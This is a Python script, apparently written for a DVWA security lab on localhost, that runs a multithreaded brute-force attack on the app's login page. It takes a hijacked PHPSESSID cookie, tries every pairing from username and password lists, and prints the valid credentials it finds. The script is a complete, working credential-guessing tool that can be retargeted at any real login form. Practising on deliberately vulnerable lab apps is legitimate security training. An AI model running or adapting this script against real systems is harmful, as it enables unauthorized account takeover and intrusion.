import requests
import time
from threading import Thread, Lock

class BruteForceDVWA:
    def __init__(self, target_url, session_cookie, security_level="low"):
        self.target_url = target_url
        self.session_cookie = session_cookie
        self.security_level = security_level
        self.valid_credentials = []
        self.lock = Lock()
        self.requests_count = 0
        self.start_time = None
        
    def test_credentials(self, username, password):
        """Test a single username/password combination"""
        cookies = {
            'PHPSESSID': self.session_cookie,
            'security': self.security_level
        }
        
        params = {
            'username': username,
            'password': password,
            'Login': 'Login'
        }
        
        try:
            response = requests.get(
                self.target_url,
                params=params,
                cookies=cookies,
                timeout=5
            )
            
            with self.lock:
                self.requests_count += 1
            
            if "Welcome to the password protected area" in response.text:
                with self.lock:
                    self.valid_credentials.append((username, password))
                print(f"LOGIN EXITOSO: {username}:{password}")
                return True
            else:
                print(f"LOGIN FALLIDO {username}:{password}")
                return False
                
        except Exception as e:
            return False
    
    def brute_force_attack(self, username_list, password_list, max_threads=5):
        """Ejecutar ataque de fuerza bruta con múltiples hilos"""
        self.start_time = time.time()
        threads = []
    
        for username in username_list:
            for password in password_list:

                while len([t for t in threads if t.is_alive()]) >= max_threads:
                    time.sleep(0.1)
                thread = Thread(target=self.test_credentials, args=(username, password))
                thread.daemon = True
                thread.start()
                threads.append(thread)
        

        for thread in threads:
            thread.join()
        

        self.show_results()
    
    def show_results(self):
        """Mostrar resultados del ataque"""
        elapsed_time = time.time() - self.start_time

        
        if self.valid_credentials:
            print("\n CREDENCIALES VÁLIDAS:")
            for i, (user, pwd) in enumerate(self.valid_credentials, 1):
                print(f"    {i}. {user}:{pwd}")
        else:
            print("\n[-] No se encontraron credenciales válidas")


if __name__ == "__main__":

    TARGET_URL = "http://127.0.0.1:4280/vulnerabilities/brute/"
    PHPSESSID = "e9b902d1b70ef554fe2e99776b17fea7"  # SESSID EN SESION ACTUAL DE COOKIES DVWA
    

    usuarios = ["admin", "pablo", "gordonb", "123abc", "testing", "abc123", ""]
    contraseñas = ["password", "letmein", "abc123", "charley", "123456", "admin"]
    

    brute_force = BruteForceDVWA(TARGET_URL, PHPSESSID)
    brute_force.brute_force_attack(usuarios, contraseñas, max_threads=10)